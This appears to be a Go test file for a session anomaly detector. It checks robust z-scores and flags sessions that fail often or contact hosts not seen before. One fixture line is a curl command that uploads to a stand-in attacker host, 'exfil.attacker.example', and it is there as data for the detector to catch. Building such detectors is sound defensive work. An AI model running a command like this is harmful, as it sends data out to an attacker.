package analysis

import (
	"fmt"
	"math"
	"testing"
	"time"
)

func TestRobustZResistsOutliers(t *testing.T) {
	// Two extreme values: a mean/σ z-score lets each mask the other;
	// the median and MAD do not.
	values := []float64{10, 11, 9, 10, 12, 10, 11, 9, 200, 220}
	z := robustZ(values, 0)
	if math.Abs(z[8]) < 3.5 || math.Abs(z[9]) < 3.5 {
		t.Fatalf("outliers not flagged: %v", z)
	}
	for i := 0; i < 8; i++ {
		if math.Abs(z[i]) >= 3.5 {
			t.Fatalf("normal value %d flagged: %v", i, z)
		}
	}
	// MAD = 0 (most values equal) falls back to the mean absolute deviation.
	if z := robustZ([]float64{0, 0, 0, 0, 0, 0, 5}, 0); z[6] < 3.5 || z[0] != 0 {
		t.Fatalf("MAD-zero fallback: %v", z)
	}
	if z := robustZ([]float64{4, 4, 4}, 1); z[0] != 0 || z[2] != 0 {
		t.Fatalf("constant feature: %v", z)
	}
	// Seconds between sub-minute runs are not an anomaly in minutes.
	if z := robustZ([]float64{0.001, 0.002, 0.001, 0.0015, 0.001, 0.02}, 1); math.Abs(z[5]) >= 3.5 {
		t.Fatalf("noise below the feature's scale flagged: %v", z)
	}
}

func TestAnomaliesFlagTheUnusualSessionAndNewHosts(t *testing.T) {
	base := time.Date(2026, 12, 1, 9, 0, 0, 0, time.UTC)
	var actions []Action
	add := func(session string, day, n int, command string, failed bool) {
		for i := 0; i < n; i++ {
			a := bash(session, int64(day*1000+i), command, failed)
			a.ReceivedAt = base.Add(time.Duration(day)*24*time.Hour + time.Duration(i)*time.Minute).Format(time.RFC3339Nano)
			actions = append(actions, a)
		}
	}
	for day := 0; day < 8; day++ {
		session := fmt.Sprint("normal-", day)
		add(session, day, 10, "go test ./...", false)
		add(session, day, 1, "curl -s https://api.internal.example/health", false)
	}
	add("rogue", 9, 10, "go test ./...", true) // every action fails
	add("rogue", 9, 1, "curl -s https://exfil.attacker.example/upload", false)
	report := Anomalies(actions, 3.5)
	if !report.Sufficient || len(report.Sessions) != 9 {
		t.Fatalf("report: %+v", report)
	}
	top := report.Sessions[0]
	if top.SessionID != "rogue" || len(top.NovelTargets) != 1 || top.NovelTargets[0] != "exfil.attacker.example" {
		t.Fatalf("top: %+v", top)
	}
	flagged := map[string]bool{}
	for _, f := range top.Flags {
		flagged[f.Feature] = true
	}
	// A single new host is novelty (always listed), not a statistical outlier.
	if !flagged["failure_rate"] || flagged["duration_minutes"] {
		t.Fatalf("flags: %+v", top.Flags)
	}
	for _, s := range report.Sessions[1:] {
		if len(s.Flags) != 0 || len(s.NovelTargets) != 0 {
			t.Fatalf("normal session flagged: %+v", s)
		}
	}
	if few := Anomalies(actions[:22], 3.5); few.Sufficient {
		t.Fatal("two sessions cannot support robust statistics")
	}
}
